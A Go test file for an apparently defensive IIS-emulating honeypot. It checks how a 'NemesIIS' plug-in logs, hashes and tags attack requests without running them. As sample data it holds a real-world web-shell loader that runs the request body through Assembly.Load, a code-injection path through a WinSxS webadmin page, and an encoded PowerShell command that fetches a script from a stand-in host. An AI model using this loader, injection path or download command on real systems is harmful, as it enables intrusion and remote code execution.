package core

import (
	"bufio"
	"bytes"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"
)

// nemLoader is the NemesIIS loader seen in the wild: the request body into HttpContext.Items, then
// Assembly.Load of it and its type D.
var nemLoader = []string{"Dim t=HttpContext.Current", "t.Items(0)=t.Request.BinaryRead(t.Request.ContentLength)",
	`System.Reflection.Assembly.Load(t.Items(0)).CreateInstance("D")`, "t.Response.End"}

// nemPE is a minimal PE32+ file for machine, a .NET assembly when dotnet is set, with extra after it.
func nemPE(machine uint16, dotnet bool, extra string) []byte {
	b := make([]byte, 0x200)
	copy(b, "MZ")
	binary.LittleEndian.PutUint32(b[0x3c:], 0x80)
	copy(b[0x80:], "PE\x00\x00")
	binary.LittleEndian.PutUint16(b[0x84:], machine)
	binary.LittleEndian.PutUint16(b[0x80+24:], 0x20b)
	if dotnet {
		binary.LittleEndian.PutUint32(b[0x80+24+112+14*8:], 0x2008)
	}
	return append(b, extra...)
}

// nemTest is the shipped persona with the NemesIIS plug-in enabled and its events in log.
type nemTest struct {
	s   *Server
	log *intelLog
}

func newNemTest(t *testing.T) *nemTest {
	t.Helper()
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	log := &intelLog{}
	s := NewServer(p, NewTelemetry(log))
	s.Pool, s.NoDelay = pool, true
	s.T.IOC, _ = LoadIOCs("", p)
	pl, err := loadPlugin("../../plugins/iis-nemesiis", s.P)
	if err != nil {
		t.Fatal(err)
	}
	s.P.plugins, s.enabled = append(s.P.plugins, pl), append(s.enabled, pl)
	return &nemTest{s: s, log: log}
}

// nemPath is the request target that injects code (one statement a line) through the WinSxS page.
func nemPath(code ...string) string {
	segs := strings.Split("/(S(ab12cd34ef56gh78))/x\u201c\u2028"+strings.Join(code, "\u2028")+"\u2028'"+strings.Repeat("/...", 8)+
		"/Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2/default.aspx", "/")
	for i := range segs {
		segs[i] = url.PathEscape(segs[i])
	}
	return strings.Join(segs, "/")
}

// send makes one request as user agent ua (a new adversary for each) with body (sized unless
// unsized is set) and header name and value pairs.
func (n *nemTest) send(method, ua string, body []byte, unsized bool, code []string, hdr ...string) *httptest.ResponseRecorder {
	var rd io.Reader
	if body != nil {
		rd = bytes.NewReader(body)
		if unsized {
			rd = io.MultiReader(rd) // not a type httptest sizes
		}
	}
	req := httptest.NewRequest(method, nemPath(code...), rd)
	req.Header.Set("User-Agent", ua)
	for i := 0; i+1 < len(hdr); i += 2 {
		req.Header.Set(hdr[i], hdr[i+1])
	}
	rec := httptest.NewRecorder()
	n.s.handle(rec, req)
	return rec
}

// events are the logged events named name, in order.
func (n *nemTest) events(name string) []map[string]any {
	var out []map[string]any
	for _, l := range strings.Split(n.log.String(), "\n") {
		var ev map[string]any
		if json.Unmarshal([]byte(l), &ev) == nil && ev["event"] == name {
			out = append(out, ev)
		}
	}
	return out
}

// last is the last event named name of the adversary whose request event has ua.
func (n *nemTest) last(name, ua string) map[string]any {
	adv := ""
	for _, ev := range n.events("request") {
		if ev["ua"] == ua {
			adv, _ = ev["adversary"].(string)
		}
	}
	var out map[string]any
	for _, ev := range n.events(name) {
		if ev["adversary"] == adv {
			out = ev
		}
	}
	return out
}

func (n *nemTest) ioc(kind, value string) bool {
	return slices.ContainsFunc(n.events("ioc"), func(ev map[string]any) bool { return ev["kind"] == kind && ev["value"] == value })
}

func nemBodyLen(ev map[string]any) (declared, read float64) {
	m, _ := ev["body_len"].(map[string]any)
	declared, _ = m["declared"].(float64)
	read, _ = m["read"].(float64)
	return
}

// nemOneLoad is the event's one load, or nil if it has none or more.
func nemOneLoad(ev map[string]any) map[string]any {
	if l, _ := ev["loads"].([]any); len(l) == 1 {
		m, _ := l[0].(map[string]any)
		return m
	}
	return nil
}

func nemHas(list any, v string) bool {
	l, _ := list.([]any)
	return slices.Contains(l, any(v))
}

// A loader posts a .NET assembly (or sends it with GET): the body is hashed and inspected in the
// sandbox, never kept or run; it loads, so the reply is empty. Its hash and the address in its
// strings become IOCs, and the request shows T1620 at stage 2.
func TestNemesIISLoaderBody(t *testing.T) {
	n := newNemTest(t)
	asm := nemPE(0x8664, true, "\x00http://198.51.100.7/stage4\x00")
	sum := sha256.Sum256(asm)
	for _, method := range []string{"POST", "GET"} {
		ua := "loader-" + method
		rec := n.send(method, ua, asm, false, nemLoader, "Content-Type", "application/octet-stream")
		if rec.Code != 200 || rec.Body.Len() != 0 {
			t.Fatalf("%s: %d %q", method, rec.Code, rec.Body.String())
		}
		ev := n.last("nemesiis", ua)
		if d, r := nemBodyLen(ev); d != float64(len(asm)) || r != float64(len(asm)) || ev["body_sha256"] != hex.EncodeToString(sum[:]) || ev["body_truncated"] != false {
			t.Errorf("%s: body fields %v", method, ev)
		}
		if k, _ := ev["body_kind"].(map[string]any); k["kind"] != "pe" || k["dotnet"] != true || k["arch"] != "x86-64" {
			t.Errorf("%s: body_kind %v", method, ev["body_kind"])
		}
		if _, ok := ev["body"]; ok {
			t.Errorf("%s: a binary body logged as text", method)
		}
		if l := nemOneLoad(ev); l["source"] != "body" || l["ok"] != true || l["sha256"] != hex.EncodeToString(sum[:]) || l["kind"] != "pe" ||
			l["dotnet"] != true || l["size"] != float64(len(asm)) {
			t.Errorf("%s: loads %v", method, ev["loads"])
		}
		if ev["class"] != "loader" || ev["error"] != "" || !nemHas(ev["attack"], "T1620") || ev["unparsed"] != nil {
			t.Errorf("%s: %v", method, ev)
		}
		req := n.last("request", ua)
		if req["trigger"] != "nemesiis.loader" || req["stage"] != 2.0 || !nemHas(req["attack"], "T1620") || !nemHas(req["attack"], "T1190") {
			t.Errorf("%s: request %v", method, req)
		}
		if strings.Contains(n.log.String(), base64.StdEncoding.EncodeToString(asm[:64])) {
			t.Errorf("%s: the body's bytes were logged", method)
		}
	}
	if !n.ioc("file", hex.EncodeToString(sum[:])) || !n.ioc("url", "http://198.51.100.7/") {
		t.Errorf("IOCs: %v", n.events("ioc"))
	}
	if !slices.ContainsFunc(n.events("attack"), func(ev map[string]any) bool { return ev["technique"] == "T1620" && nemHas(ev["tactics"], "stealth") }) {
		t.Errorf("no T1620 attack event")
	}
}

// With no body the load fails as .NET's does: the 500 page, still stage 2 and T1620.
func TestNemesIISLoaderEmptyBody(t *testing.T) {
	n := newNemTest(t)
	rec := n.send("GET", "loader-empty", nil, false, nemLoader)
	if rec.Code != 500 || !strings.Contains(rec.Body.String(), "Runtime Error") {
		t.Fatalf("%d %q", rec.Code, rec.Body.String())
	}
	ev := n.last("nemesiis", "loader-empty")
	for _, k := range []string{"body_len", "body_sha256", "body_truncated", "body_kind", "body"} {
		if _, ok := ev[k]; ok {
			t.Errorf("%s with no body: %v", k, ev)
		}
	}
	if l := nemOneLoad(ev); l["source"] != "body" || l["ok"] != false || l["size"] != 0.0 {
		t.Errorf("loads %v", ev["loads"])
	}
	if e, _ := ev["error"].(string); !strings.HasPrefix(e, "Could not load file or assembly '0 bytes loaded from App_Web_") || !nemHas(ev["attack"], "T1620") {
		t.Errorf("%v", ev)
	}
	if req := n.last("request", "loader-empty"); req["trigger"] != "nemesiis.loader" || req["stage"] != 2.0 || req["status"] != 500.0 {
		t.Errorf("request %v", req)
	}
	// a native program in the body does not load either
	if rec := n.send("POST", "loader-native", nemPE(0x8664, false, ""), false, nemLoader); rec.Code != 500 {
		t.Errorf("native PE: %d", rec.Code)
	}
	if k, _ := n.last("nemesiis", "loader-native")["body_kind"].(map[string]any); k["kind"] != "pe" || k["dotnet"] != false {
		t.Errorf("native body_kind %v", k)
	}
}

// A body declared over IIS's maxAllowedContentLength (30000000 bytes) gets IIS's 404.13 before any
// page runs: the not-found page, nothing read, no engine run. A body over maxRequestLength but within
// that still gets ASP.NET's 500.
func TestNemesIISContentLengthFilter(t *testing.T) {
	n := newNemTest(t)
	req := httptest.NewRequest("POST", nemPath(`Response.Write("ran")`), strings.NewReader("d=short"))
	req.Header.Set("User-Agent", "filter-404")
	req.ContentLength = iisMaxContent + 1
	rec := httptest.NewRecorder()
	n.s.handle(rec, req)
	if rec.Code != 404 || rec.Body.String() != string(n.s.P.notFound) {
		t.Errorf("over 30000000: %d %.200q", rec.Code, rec.Body.String())
	}
	ev := n.last("nemesiis", "filter-404")
	if d, _ := nemBodyLen(ev); ev["error"] != "404.13" || d != iisMaxContent+1 || ev["code"] != nil || len(n.events("engine_error")) > 0 {
		t.Errorf("event %v", ev)
	}
	if r := n.last("request", "filter-404"); r["status"] != 404.0 {
		t.Errorf("request %v", r)
	}
	rec = n.send("POST", "filter-500", bytes.Repeat([]byte("a"), 5<<20), false, []string{`Response.Write("ran")`})
	if rec.Code != 500 || !strings.Contains(rec.Body.String(), "Runtime Error") {
		t.Errorf("5 MiB: %d %.200q", rec.Code, rec.Body.String())
	}
}

// A body over the site's maxRequestLength (4096 KB in the test persona) gets ASP.NET's 500; its
// first 4 MiB are still read and hashed, sized or unsized, and the rest is left. Within the limit
// the whole body is read, and TotalBytes is what was read.
func TestNemesIISBodyCap(t *testing.T) {
	n := newNemTest(t)
	big := append(nemPE(0x8664, true, ""), bytes.Repeat([]byte{0xcc}, 5<<20)...)[:5<<20]
	head := sha256.Sum256(big[:4<<20])
	byTotal := []string{"Assembly.Load(Request.BinaryRead(Request.TotalBytes))", `Response.Write(Request.ContentLength & "/" & Request.TotalBytes)`}
	for _, unsized := range []bool{false, true} {
		ua := "cap-" + strconv.FormatBool(unsized)
		if rec := n.send("POST", ua, big, unsized, byTotal); rec.Code != 500 || !strings.Contains(rec.Body.String(), "Runtime Error") {
			t.Fatalf("unsized %v: %d %.200q", unsized, rec.Code, rec.Body.String())
		}
		ev := n.last("nemesiis", ua)
		d, r := nemBodyLen(ev)
		if want := map[bool]float64{false: 5 << 20, true: -1}[unsized]; d != want || r != 4<<20 || ev["body_truncated"] != true ||
			ev["body_sha256"] != hex.EncodeToString(head[:]) || ev["error"] != "Maximum request length exceeded." || ev["injected"] != true {
			t.Errorf("unsized %v: %v", unsized, ev)
		}
		if loads, _ := ev["loads"].([]any); len(loads) > 0 {
			t.Errorf("unsized %v: the refused page loaded %v", unsized, loads)
		}
	}
	// the same body within a 10240 KB limit is read whole
	nemMaxRequest(t, n, "10240")
	whole := sha256.Sum256(big)
	for _, unsized := range []bool{false, true} {
		ua := "within-" + strconv.FormatBool(unsized)
		want := map[bool]string{false: "5242880/5242880", true: "0/5242880"}[unsized] // an unsized body has no Content-Length
		if rec := n.send("POST", ua, big, unsized, byTotal); rec.Code != 200 || rec.Body.String() != want {
			t.Fatalf("unsized %v: %d %q", unsized, rec.Code, rec.Body.String())
		}
		ev := n.last("nemesiis", ua)
		if _, r := nemBodyLen(ev); r != 5<<20 || ev["body_truncated"] != false || ev["body_sha256"] != hex.EncodeToString(whole[:]) {
			t.Errorf("unsized %v: %v", unsized, ev)
		}
	}
	// a limit over the read cap: the bytes past it are not seen, and the body is refused the same way
	nemMaxRequest(t, n, "20480")
	over := make([]byte, nemesiisRead+1)
	if rec := n.send("POST", "read-cap", over, false, byTotal); rec.Code != 500 {
		t.Errorf("read cap: %d", rec.Code)
	}
	if ev := n.last("nemesiis", "read-cap"); ev["error"] != "Maximum request length exceeded." {
		t.Errorf("read cap: %v", ev)
	} else if _, r := nemBodyLen(ev); r != nemesiisRead {
		t.Errorf("read cap: read %v", r)
	}
	// an unsized body that ends inside the cap is whole; the observed loader reads ContentLength
	// bytes of it, none, and fails
	if rec := n.send("POST", "cap-small", []byte("tiny body"), true, nemLoader); rec.Code != 500 {
		t.Errorf("small unsized: %d", rec.Code)
	}
	if ev := n.last("nemesiis", "cap-small"); ev["body_truncated"] != false || ev["body"] != "tiny body" {
		t.Errorf("small unsized: %v", ev)
	}
	if b, declared, cut, long := readNemesiisBody(httptest.NewRequest("POST", "/", strings.NewReader("abc")), 3); string(b) != "abc" || declared != 3 || cut || long {
		t.Errorf("sized: %q %d %v %v", b, declared, cut, long)
	}
	if b, declared, cut, long := readNemesiisBody(httptest.NewRequest("POST", "/", strings.NewReader("abcd")), 3); string(b) != "abc" || declared != 4 || !cut || !long {
		t.Errorf("sized, long: %q %d %v %v", b, declared, cut, long)
	}
}

// nemMaxRequest sets maxRequestLength (KB) in the test site's web.config.
func nemMaxRequest(t *testing.T, n *nemTest, kb string) {
	t.Helper()
	h := n.s.P.world.WinHost(n.s.P.world.Web.Host)
	name := n.s.P.Identity.WebRoot + `\web.config`
	cfg, ok := h.Files[name]
	if !ok || !reMaxRequest.MatchString(cfg) {
		t.Fatalf("%s has no maxRequestLength", name)
	}
	h.Files[name] = regexp.MustCompile(`maxRequestLength="\d+"`).ReplaceAllString(cfg, `maxRequestLength="`+kb+`"`)
}

// A text body is logged (cut at 16 KiB) and read for indicators, also inside the layers it carries
// encoded; a Windows command line in it gives its techniques.
func TestNemesIISBodyEncodedCommand(t *testing.T) {
	n := newNemTest(t)
	cmd := "powershell -nop -c iwr http://203.0.113.9/a.ps1"
	text := base64.StdEncoding.EncodeToString([]byte(cmd)) + "\n" + strings.Repeat("# padding line\n", 1300)
	if rec := n.send("POST", "text-body", []byte(text), false, []string{`Response.Write("ok")`}, "Content-Type", "text/plain"); rec.Code != 200 || rec.Body.String() != "ok" {
		t.Fatalf("%d %q", rec.Code, rec.Body.String())
	}
	ev := n.last("nemesiis", "text-body")
	if b, _ := ev["body"].(string); len(b) > nemesiisLog || len(b) < nemesiisLog-3 || !strings.HasPrefix(b, base64.StdEncoding.EncodeToString([]byte(cmd))+"\uFFFD# padding") ||
		ev["logged_truncated"] != true {
		t.Errorf("body %d bytes, logged_truncated %v: %.80q", len(b), ev["logged_truncated"], b)
	}
	if _, ok := ev["body_kind"]; ok {
		t.Errorf("text has a body_kind: %v", ev)
	}
	if !n.ioc("url", "http://203.0.113.9/") {
		t.Errorf("no url IOC: %v", n.events("ioc"))
	}
	if !slices.ContainsFunc(n.events("payload_decoded"), func(ev map[string]any) bool { return ev["api"] == "body" && nemHas(ev["layers"], cmd) }) {
		t.Errorf("no payload_decoded: %v", n.events("payload_decoded"))
	}
	if !nemHas(ev["attack"], "T1105") {
		t.Errorf("command techniques: %v", ev["attack"])
	}
	// text that is no command line gives its indicators but no technique
	n.send("POST", "text-plain", []byte("see http://203.0.113.10/x for details"), false, []string{`Response.Write("ok")`})
	if ev := n.last("nemesiis", "text-plain"); nemHas(ev["attack"], "T1105") || !n.ioc("url", "http://203.0.113.10/") || ev["logged_truncated"] != false {
		t.Errorf("plain text: %v", ev)
	}
	// a probe's body (no breakout) gives its indicators too
	probe := httptest.NewRequest("POST", "/(S(ab12cd34ef56gh78))"+strings.Repeat("/...", 8)+
		"/Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2/default.aspx", strings.NewReader("http://203.0.113.11/p"))
	probe.Header.Set("User-Agent", "probe-body")
	rec := httptest.NewRecorder()
	if n.s.handle(rec, probe); rec.Code != 404 {
		t.Fatalf("probe: %d", rec.Code)
	}
	if ev := n.last("nemesiis", "probe-body"); ev["injected"] != false || ev["body"] != "http://203.0.113.11/p" || !n.ioc("url", "http://203.0.113.11/") {
		t.Errorf("probe: %v", ev)
	}
}

// An urlencoded body fills Request.Form up to the site's maxRequestLength, as ASP.NET 4.x fills it
// (a 70 KiB form too), and is still hashed. A body that ended early fills nothing and says so.
func TestNemesIISFormStillParsed(t *testing.T) {
	n := newNemTest(t)
	code := []string{`Dim d=Request.Form("d")`, `Response.Write(Request.Form("c") & "|" & d.Length)`}
	if rec := n.send("POST", "form-small", []byte("c=v1&d=2"), false, code, "Content-Type", "application/x-www-form-urlencoded"); rec.Body.String() != "v1|1" {
		t.Errorf("small form: %q", rec.Body.String())
	}
	long := []byte("c=v2&d=" + strings.Repeat("x", 70<<10))
	if rec := n.send("POST", "form-long", long, false, code, "Content-Type", "application/x-www-form-urlencoded"); rec.Body.String() != "v2|71680" {
		t.Errorf("long form: %d %.200q", rec.Code, rec.Body.String())
	}
	ev := n.last("nemesiis", "form-long")
	if _, r := nemBodyLen(ev); r != float64(len(long)) {
		t.Errorf("long form read %v", r)
	}
	if _, ok := ev["form_skipped"]; ok {
		t.Errorf("long form: %.300v", ev)
	}
	// a body that ends before its Content-Length: the page gets no form
	req := httptest.NewRequest("POST", nemPath(code...), strings.NewReader("c=v3&d=xx"))
	req.ContentLength = 100
	req.Header.Set("User-Agent", "form-cut")
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	rec := httptest.NewRecorder()
	if n.s.handle(rec, req); rec.Body.String() != "|0" {
		t.Errorf("cut form: %d %q", rec.Code, rec.Body.String())
	}
	if ev := n.last("nemesiis", "form-cut"); ev["form_skipped"] != "cut" || ev["body_truncated"] != true {
		t.Errorf("cut form: %v", ev)
	}
	// a collection keeps its first 1000 names (aspnet:MaxHttpCollectionKeys)
	var b strings.Builder
	for i := range 1001 {
		fmt.Fprintf(&b, "k%d=%d&", i, i)
	}
	keys := []string{`Response.Write(Request.Form("k999") & "|" & Request.Form("k1000"))`}
	if rec := n.send("POST", "form-keys", []byte(b.String()), false, keys, "Content-Type", "application/x-www-form-urlencoded"); rec.Body.String() != "999|" {
		t.Errorf("1001 names: %d %q", rec.Code, rec.Body.String())
	}
}

// A form over the site's maxRequestLength is not parsed: the page is refused with ASP.NET's 500
// and nothing it would do is kept; a missing page is refused the same way.
func TestNemesIISFormOverLimit(t *testing.T) {
	n := newNemTest(t)
	body := []byte("d=" + strings.Repeat("A", 4<<20))
	code := []string{`HttpRuntime.Cache("k")=Request.Form("d")`, `Response.Write("stored")`}
	rec := n.send("POST", "form-over", body, false, code, "Content-Type", "application/x-www-form-urlencoded")
	if rec.Code != 500 || !strings.Contains(rec.Body.String(), "Runtime Error") {
		t.Fatalf("%d %.200q", rec.Code, rec.Body.String())
	}
	ev := n.last("nemesiis", "form-over")
	if ev["form_skipped"] != "over_limit" || ev["error"] != "Maximum request length exceeded." || ev["injected"] != true || ev["code"] == nil {
		t.Errorf("%v", ev)
	}
	if r := n.send("GET", "form-over", nil, false, []string{`Response.Write("[" & HttpRuntime.Cache("k") & "]")`}); r.Body.String() != "[]" {
		t.Errorf("the refused page stored %q", r.Body.String())
	}
	// a page that is not there, with the same body
	probe := httptest.NewRequest("POST", "/(S(ab12cd34ef56gh78))"+strings.Repeat("/...", 8)+"/Windows/WinSxS/none/default.aspx", bytes.NewReader(body))
	probe.Header.Set("User-Agent", "form-over-404")
	probe.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	rec = httptest.NewRecorder()
	if n.s.handle(rec, probe); rec.Code != 500 {
		t.Errorf("missing page: %d", rec.Code)
	}
	if ev := n.last("nemesiis", "form-over-404"); ev["form_skipped"] != "over_limit" || ev["injected"] != false {
		t.Errorf("missing page: %v", ev)
	}
}

// A client that sends Expect: 100-continue gets the interim reply and its body is read, as IIS reads
// it when the page asks (decision 3b).
func TestNemesIISExpectContinue(t *testing.T) {
	n := newNemTest(t)
	srv := httptest.NewServer(BodyDeadline(n.s))
	defer srv.Close()
	c, err := net.Dial("tcp", srv.Listener.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(20 * time.Second))
	asm := nemPE(0x14c, true, "")
	head := "POST " + nemPath(nemLoader...) + " HTTP/1.1\r\nHost: example.com\r\nUser-Agent: expect-client\r\nContent-Type: application/octet-stream\r\n" +
		"Content-Length: " + strconv.Itoa(len(asm)) + "\r\nExpect: 100-continue\r\n\r\n"
	if _, err := io.WriteString(c, head); err != nil {
		t.Fatal(err)
	}
	br := bufio.NewReader(c)
	r1, err := http.ReadResponse(br, nil)
	if err != nil || r1.StatusCode != 100 {
		t.Fatalf("interim reply: %v %v", r1, err)
	}
	c.Write(asm)
	r2, err := http.ReadResponse(br, nil)
	if err != nil || r2.StatusCode != 200 {
		t.Fatalf("reply: %v %v", r2, err)
	}
	r2.Body.Close()
	if ev := n.last("nemesiis", "expect-client"); ev == nil || ev["class"] != "loader" || ev["error"] != "" {
		t.Errorf("%v", ev)
	} else if _, r := nemBodyLen(ev); r != float64(len(asm)) {
		t.Errorf("read %v of %d", r, len(asm))
	}
}
